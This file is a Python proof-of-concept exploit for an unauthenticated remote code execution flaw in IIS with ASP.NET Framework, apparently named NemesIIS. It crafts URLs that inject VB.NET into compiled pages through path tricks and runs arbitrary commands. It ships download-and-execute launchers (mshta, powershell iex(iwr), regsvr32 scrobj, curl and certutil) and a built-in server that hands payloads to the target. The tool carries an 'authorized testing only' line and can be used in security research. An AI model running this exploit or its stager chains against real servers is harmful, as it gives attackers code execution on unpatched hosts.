#!/usr/bin/env python3
"""PoC for CVE-2026-142748 (NemesIIS): unauthenticated RCE in IIS + ASP.NET Framework.

Sends one crafted GET request to a stock IIS site. VB.NET injected into the
source that ASP.NET generates for a page runs when IIS compiles that page, and
sets a response header, X-N: <nonce>. A hit is a VULNERABLE result.

The injected command runs in a Shared Sub New, i.e. before the page is rendered.

COMMANDS:
  --cmd "<cmd>"            short command, base64, carried inside the URL.
  --url <url>              stager mode: the request carries a short launcher and the
                           payload is fetched from there. No length limit.
  --file x --serve         same, but served from this host instead of a remote URL.
  --runner <name>          how the payload is launched (mshta, powershell, regsvr32,
                           curl, certutil). The payload must match the runner.

The URL is the constraint: http.sys MaxUrlLength is 4096 by default and much lower
on some hosts, and every '/' costs 15 characters of path padding. Watch url_length=
and stay under --max-url. --no-marker, --pad and --pop exist to buy room.

Standard library only, one explicit target, no command execution locally.
For authorized testing only.
"""

import argparse
import base64
import hashlib
import re
import socket
import ssl
import sys
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlsplit

# -enc for base64(UTF-16LE) commands: pipes, quotes and spaces never touch the
# filename charset. -w hidden / -noninteractive because the app pool runs in a
# service session with no console.
_PS_PREFIX_ENC = "powershell%20-enc%20"

LS = "%E2%80%A8"  # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C"  # U+201C / U+201D open and close VB.NET string literals and are
RQ = "%E2%80%9D"  # legal in Windows file names, unlike the ASCII double quote

# A second channel: the nonce in a response header, for sites and proxies that
# rewrite the body. The nonce is chosen by this script and appears in the URL, so
# the header is matched by name and by exact value.
_HEADER = "X-N"

# Delivery runners: how the shell reaches your payload. Shortest first.
# Each entry is (command template, extension your payload must have).
# %26 is '&': it chains download and execute inside cmd /c.
RUNNERS = {
    "mshta": ("mshta%20{url}", "hta"),
    "powershell": ("powershell%20-c%20iex(iwr%20{url})", "txt"),
    "regsvr32": ("regsvr32%20/s%20/n%20/u%20/i:{url}%20scrobj.dll", "sct"),
    "curl": ("cmd%20/c%20curl%20-s%20-o%20%25TEMP%25%5Ca.cmd%20{url}%26%25TEMP%25%5Ca.cmd", "cmd"),
    "certutil": ("cmd%20/c%20certutil%20-urlcache%20-split%20-f%20%25TEMP%25%5Ca.cmd%20{url}"
                 "%26%25TEMP%25%5Ca.cmd", "cmd"),
}


def _vb(text):
    return LQ + text + RQ


# VB.NET lines, U+2028-separated, that replace the #ExternalSource file name.
# Shell() does not wait for the child, so the header is set before it and r.End
# flushes immediately after. Sub R(__ctrl) reopens a sub for the rest of the
# generated file, and the parameter name must stay: Option Explicit is on and the
# tail references it.
_UNIVERSAL_BODY = (
    ":" + RQ + ",1)",
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response:r.Headers(" + _vb(_HEADER) + ")=" + _vb("{nonce}"),
    "Shell(" + _vb("{prefix}{ps}") + "):r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)
# --no-marker: no header, so no confirmation, but the Dim line goes with it.
_UNIVERSAL_BODY_NO_MARKER = (
    ":" + RQ + ",1)",
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Shell(" + _vb("{prefix}{ps}") + "):HttpContext.Current.Response.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

# WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
# DCS-compressed file without a language directive, so ASP.NET compiles it as
# VB.NET. The directory name depends on the .NET Framework build, the Windows
# version and the architecture. A 64-bit Windows carries the x86 component as
# well, so the amd64 and ARM64 names come last, as a fallback.
WINSXS_DIRS = (
    # x86. Windows Server 2019 and 2016, in-box .NET Framework (tested on VMs installed
    # from Microsoft's evaluation media)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    # Windows Server 2022, in-box .NET Framework 4.8 (lab tested)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # Windows Server 2025, in-box 4.8.1 (tested on a VM installed from Microsoft's evaluation
    # media; Windows 11 LTSC 2024 carries the same component)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11, in-box 4.8.1 (name from Microsoft's media; not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Offline installers on Windows 10 / Server 2016 and later (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  # 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2
    # Offline installers on Windows 8.1 / Server 2012 R2 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    # Offline installers on Windows 8 / Server 2012 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
    # amd64, the same builds. Windows Server 2019, 2016, 2022 and 2025 in-box were tried on
    # VMs; the rest were read from Microsoft's media and installers (not tested here)
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",  # 2019, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",  # 2016, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",  # 2022, 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",  # 2025, 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  # Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  # 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",  # 4.6.2
    # ARM64: Windows 11 on ARM64 (in-box 4.8.1) and the 4.8.1 offline installer, read from
    # Microsoft's media and installer (not tested here: no ARM64 system was available)
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)


def path_universal(winsxs_dir, nonce, ps, prefix, body=_UNIVERSAL_BODY, pad=0, pop=0):
    lines = tuple(line.replace("{nonce}", nonce).replace("{prefix}", prefix).replace("{ps}", ps)
                  for line in body)
    head = "/(X(A))/" + LS.join(lines + ("'",))
    segs = head.count("/") - 2
    # 's' sets how many '\..' can land in the path region (3 chars each, so 3 's' per
    # one); the '\..' must outnumber everything ReduceVirtualPath has to eat back to '/'.
    # pad and pop stretch the trim so the physical path lands on default.aspx whatever
    # the webroot depth and length are.
    return (
        head
        + "/..." * (8 + segs) + "/Windows/WinSxS/" + winsxs_dir
        + "/default.aspx/" + "s" * (42 + 9 * segs + pad)
        + "/..?" + "\\.." * (16 + 3 * segs + pop) + "?x"
    )


def build_request(target, path):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    tls = parts.scheme == "https"
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + parts.netloc + "\r\n"
        "User-Agent: nemesiis-cve-2026-142748-poc\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request


def send(host, port, tls, request, timeout, insecure):
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            context = ssl.create_default_context()
            if insecure:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


# File versions of System.Web.dll that carry the fix, from the file lists of the
# cumulative updates of 2026-12-08. The 4.8 one was also seen on the lab.
FIXED_BUILDS = {"4.8.1": (4, 8, 9366, 0), "4.8": (4, 8, 4813, 0), "4.7": (4, 7, 4152, 0)}


def who_sent_400(body):
    """What a 400 says about the component that sent it, when its body tells."""
    if b"Invalid URL" in body:
        return ("http.sys, the driver in front of IIS: the URL is too long or holds a character it"
                " refuses. Shorten it: --no-marker, lower --pad, a shorter stager, or a tiny --cmd")
    if len(body) <= 16 and b"Bad Request" in body:
        return "IIS with a bare Bad Request, as the patched build answers"
    if b"maxUrlLength" in body:
        return ("ASP.NET refused the URL for its length before any page was compiled. The path is not"
                " reduced on this site, so this PoC cannot reach a page here")
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET found an invalid character in the path before any page was compiled"
    if b"Runtime Error" in body:
        return "an ASP.NET application module that failed on this URL"
    lowered = body.lower()
    if b"nginx" in lowered or b"tengine" in lowered:
        return "a web server in front of IIS"
    if not body:
        return "an empty body, as a cloud front end answers that rejects the URL before the origin"
    return None


def runtime_build(target, timeout, insecure):
    """The ASP.NET version that a detailed error page shows for a missing page,
    or None when the site does not show it."""
    host, port, tls, request = build_request(target, "/a%22b.aspx")
    try:
        response = send(host, port, tls, request, timeout, insecure)
    except OSError as error:
        print("error=" + str(error))
        return None
    found = re.search(rb"ASP\.NET Version:\s*([\d.]+)", response)
    return found.group(1).decode("ascii") if found else None


def describe_build(version):
    """Places a file version of System.Web.dll against the December 2026 update."""
    text = "ASP.NET " + version + ", read from the error page of /a%22b.aspx:"
    try:
        parts = tuple(int(piece) for piece in version.split("."))
    except ValueError:
        return text + " a build this PoC does not classify"
    if len(parts) < 3:
        return text + " a build this PoC does not classify"
    parts = (parts + (0, 0, 0, 0))[:4]
    if parts[:2] == (4, 8) and parts[2] >= 9000:
        line = "4.8.1"
    elif parts[:2] == (4, 8):
        line = "4.8"
    elif parts[:2] == (4, 7):
        line = "4.7"
    elif parts[:2] == (4, 6):
        return text + (" the 4.6 line, affected from 4.6.2. This PoC has no fixed file version for that"
                       " line: read the installed updates on the server")
    else:
        return text + " a build this PoC does not classify (the affected range is 4.6.2 to 4.8.1)"
    if parts >= FIXED_BUILDS[line]:
        return text + " the December 2026 update for the %s line is installed" % line
    return text + " before the December 2026 update for the %s line" % line


def attempt(host, port, tls, request, timeout, insecure, verbose, nonce=None):
    """Returns True when a marker came back, otherwise the HTTP status code."""
    response = send(host, port, tls, request, timeout, insecure)
    head, _, body = response.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        print(head.decode("latin-1"))
        print("body[" + str(len(body)) + "]: " + repr(body[:600]))
    print("status=" + status)
    found = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
    if found:
        print("result=VULNERABLE marker=NEMESIIS-RCE:" + found.group(1).decode("latin-1"))
        return True
    if nonce and re.search(rb"(?im)^x-n:[ \t]*" + nonce.encode("ascii") + rb"[ \t]*\r?$", head):
        print("result=VULNERABLE header=X-N:" + nonce)
        return True
    parts = status.split(" ")
    if parts[1:2] == ["400"]:
        sender = who_sent_400(body)
        if sender:
            print("400 from: " + sender)
    return parts[1] if len(parts) > 1 and parts[1].isdigit() else None


class _PayloadHandler(BaseHTTPRequestHandler):
    payload = b""
    expected = ""

    def do_GET(self):
        if self.path.split("?", 1)[0] != self.expected:
            self.send_error(404)
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(self.payload)))
        self.end_headers()
        self.wfile.write(self.payload)
        self.server.fetched = True
        print("payload fetched by " + self.client_address[0])

    def log_message(self, *args):
        pass


def local_ip():
    """The address a target on the same network can reach us on."""
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect(("8.8.8.8", 53))
        return probe.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        probe.close()


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) PoC: one GET request; prints VULNERABLE when the "
                    "injected VB.NET runs. Authorized testing only.")
    parser.add_argument("--target", required=True,
                        help="base URL of one IIS site, e.g. https://iis.example.com")
    parser.add_argument("--cmd",
                        help="short command to run on the target, base64. Default: whoami")
    parser.add_argument("--file",
                        help="local payload to serve. Needs --serve, and must match --runner")
    parser.add_argument("--url",
                        help="URL of a payload you host yourself, used instead of --serve. "
                             "Needs no local file")
    parser.add_argument("--runner", choices=sorted(RUNNERS), default="powershell",
                        help="how to launch the payload. mshta is shortest; curl and certutil "
                             "download then run in one go; regsvr32 runs a remote scriptlet")
    parser.add_argument("--serve", nargs="?", type=int, const=8000, metavar="PORT",
                        help="serve --file from this port on all interfaces (default 8000)")
    parser.add_argument("--lhost",
                        help="address the target reaches this host on (default: auto-detected)")
    parser.add_argument("--keep", type=float, default=30.0,
                        help="keep serving this many seconds after the request (default 30)")
    parser.add_argument("--max-url", type=int, default=3900,
                        help="refuse a path longer than this (default 3900, under http.sys 4096)")
    parser.add_argument("--pad", type=int, default=0,
                        help="extra 's' filler characters, if the physical path lands short")
    parser.add_argument("--pop", type=int, default=0,
                        help="extra '\\\\..' segments, if the physical path lands long")
    parser.add_argument("--no-marker", action="store_true",
                        help="drop the X-N header for another 90 characters of room")
    parser.add_argument("--winsxs", action="append",
                        help="WinSxS directory name that holds default.aspx; repeatable, "
                             "replaces the built-in names")
    parser.add_argument("--nonce",
                        help="8 lowercase hex digits: the value of the injected X-N header "
                             "and part of the request path (default: random, so each run "
                             "compiles a fresh page)")
    parser.add_argument("--timeout", type=float, default=15.0, help="socket timeout in seconds")
    parser.add_argument("--insecure", action="store_true", help="skip TLS certificate verification")
    parser.add_argument("--dry-run", action="store_true", help="print the requests instead of sending")
    parser.add_argument("--verbose", action="store_true",
                        help="print response headers and a body preview")
    args = parser.parse_args()

    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")
    if (args.file or args.url) and args.cmd:
        parser.error("--cmd is exclusive with --file/--url")
    if args.file and not (args.serve or args.url):
        parser.error("--file needs --serve, or --url if you host it yourself")
    if args.serve is not None and not args.file:
        parser.error("--serve needs --file")
    if args.serve is not None and args.url:
        parser.error("--serve and --url both provide the payload: pick one")

    nonce = args.nonce or uuid.uuid4().hex[:8]
    body = _UNIVERSAL_BODY_NO_MARKER if args.no_marker else _UNIVERSAL_BODY
    template, extension = RUNNERS[args.runner]
    server = None

    if args.file or args.url:
        payload = b""
        if args.file:
            try:
                with open(args.file, "rb") as handle:
                    payload = handle.read()
            except OSError as error:
                raise SystemExit("cannot read --file: " + str(error))
        if args.serve is not None:
            if not args.dry_run:
                served = "/" + uuid.uuid4().hex[:12] + "." + extension
                handler = type("Handler", (_PayloadHandler,),
                               {"payload": payload, "expected": served})
                server = ThreadingHTTPServer(("0.0.0.0", args.serve), handler)
                server.fetched = False
                threading.Thread(target=server.serve_forever, daemon=True).start()
                print("serving " + args.file + " (" + str(len(payload)) + " bytes)")
            else:
                served = "/" + uuid.uuid4().hex[:12] + "." + extension
            stage_url = "http://%s:%d%s" % (args.lhost or local_ip(), args.serve, served)
            print("stager url: " + stage_url)
            print("check that the target can reach it; a wrong --lhost is the usual silent miss")
        else:
            stage_url = args.url
            print("payload: " + stage_url + " (remote, nothing to serve here)")
        command = template.format(url=stage_url)
        prefix = ""
        ps = command
        print("command: " + command + " (" + str(len(command)) + " characters), runner="
              + args.runner + ", payload must be a ." + extension)
        print("note: Shell() discards the child's output, so the proof is the hit on your endpoint")
    else:
        command = args.cmd or "whoami"
        ps = base64.b64encode(command.encode("utf-16-le")).decode("ascii")
        prefix = _PS_PREFIX_ENC

    vulnerable = False
    rejects = forbidden = 0
    sent = False
    for name in (args.winsxs or WINSXS_DIRS):
        path = path_universal(name, nonce, ps, prefix, body, args.pad, args.pop)
        host, port, tls, request = build_request(args.target, path)
        if args.dry_run:
            print("GET " + path)
            print("url_length=" + str(len(path)))
            print("request_sha256=" + hashlib.sha256(request).hexdigest())
            continue
        if len(path) > args.max_url:
            print("error: request path is " + str(len(path)) + " characters, over the " + str(args.max_url)
                  + " budget. Add --no-marker, lower --pad, shorten the stager, or raise --max-url if "
                  "the host allows it")
            if server:
                server.shutdown()
            sys.exit(2)
        print("target=" + args.target + " winsxs=" + name + " url_length=" + str(len(path)))
        started = time.monotonic()
        try:
            outcome = attempt(host, port, tls, request, args.timeout, args.insecure, args.verbose, nonce)
        except OSError as error:
            print("error=" + str(error))
            continue
        sent = True
        if outcome is True:
            vulnerable = True
            break
        print("result=not confirmed")
        if outcome == "500" and time.monotonic() - started >= 0.25:
            # A compilation takes a fraction of a second; a module that fails first does not.
            print("note: 500 after %.1f s, long enough for a compilation. The page compiled, but the "
                  "injected VB.NET did not run: the application may compile pages as C# "
                  "(defaultLanguage), or the injected body is malformed. Run with --verbose for the body.")
        if outcome == "404":
            print("note: 404 means the physical path missed default.aspx. Adjust --pad and --pop.")
        rejects = rejects + 1 if outcome == "400" else 0
        forbidden = forbidden + 1 if outcome == "403" else 0
        if rejects >= 2:
            # The patched build rejects the request itself, whatever the directory name.
            # Two in a row, because a lone 400 did not repeat on every live host.
            print("stopped: 400 on two names in a row, the remaining names would be rejected the same way")
            break
        if forbidden >= 3:
            # A filter or an access policy refuses the URL shape, whatever the directory name.
            print("stopped: 403 on three names in a row, the remaining names would be refused the same way")
            break

    if server:
        if sent:
            # Shell() does not wait, so the payload may still be on its way even after a 200.
            deadline = time.monotonic() + args.keep
            while not server.fetched and time.monotonic() < deadline:
                time.sleep(0.2)
            print("payload fetched" if server.fetched
                  else "payload not fetched within %.0f s: check --lhost and the firewall" % args.keep)
        server.shutdown()

    if not vulnerable and not args.dry_run:
        version = runtime_build(args.target, args.timeout, args.insecure)
        if version:
            print("runtime build: " + describe_build(version))
    sys.exit(1 if vulnerable else 0)


if __name__ == "__main__":
    main()